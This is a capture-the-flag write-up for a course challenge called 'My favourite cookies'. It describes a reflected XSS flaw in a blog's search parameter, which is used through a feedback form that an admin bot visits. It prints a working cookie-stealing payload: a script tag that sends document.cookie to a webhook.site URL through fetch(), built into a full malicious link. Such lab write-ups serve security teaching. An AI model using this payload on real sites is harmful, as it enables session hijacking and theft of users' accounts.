# Challenge `My favourite cookies` writeup

- **Vulnerability: What type of vulnerability is being exploited
This challenge exploits a **Reflected Cross-Site Scripting (XSS)** vulnerability in two ways. Improper sanitization of input and execution of malicious JavaScript in the victim's browser.

- **Where:** Where is the vulnerability present
The vulnerability exists in the `search` parameter of the blog application, which runs any user input without proper sanitization. Additionally, the feedback form on `Link of the bug/feature request you want to report on.` accepts and **runs** any URL from the same domain.

- **Impact:** What results of exploiting this vulnerability
Essecially let's me run any command from the admin's perspective. Violating **Confidentiality** and potentially **Integrity** too.

## Steps to reproduce

1. **Test webhook.site directly**: Attempting `https://webhook.site/157b162b-c2d4-4849-a699-172956953fdb` (online service to collect your http requests) in the feedback form yields: "Sorry, the link [...] does not seem to belong to our website." This reveals a security control requiring same-origin URLs.

2. **Exploit search parameter vulnerability**: From previous challange we know the `search` parameter lacks input validation, allowing script injection. I constructed a payload using JavaScript's `fetch()` API to exfiltrate cookies:
   ```javascript
   <script>fetch('https://webhook.site/157b162b-c2d4-4849-a699-172956953fdb/?c='+document.cookie)</script>
   ```
   - `fetch()` is a modern API for making HTTP requests from JavaScript.
   - The `document.cookie` property accesses all cookies for the current domain.
   - It was given the tip that `+` sign in JavaScript string concatenation must be URL-encoded as `%2B` to prevent misinterpretation.

3. **Complete malicious URL**: Embed the encoded payload in the vulnerable search parameter:
   ```
   http://ssof2526.challenges.cwte.me:25251/?search=<script>fetch('https://webhook.site/157b162b-c2d4-4849-a699-172956953fdb/?c='%2Bdocument.cookie)</script>
   ```
   Since the URL starts with target domain it passes validation while containing the XSS payload.

4. **Submit via feedback form**: Submit the URl created in the field `Link of the bug/feature request you want to report on.` and the field `Description of the bug/feature request.` you can leave anything. The application redirects you to: "Thanks, we will now access [malicious URL] and take your feedback into consideration."

5. **Admin executes**: The admin's browser visits the link, executes the script, and sends their cookies to webhook.site.

6. **Flag extraction**: On webhook.site, on Query strings you can find the flag. An atacket could have worst intentions and inject a worst script and get more information.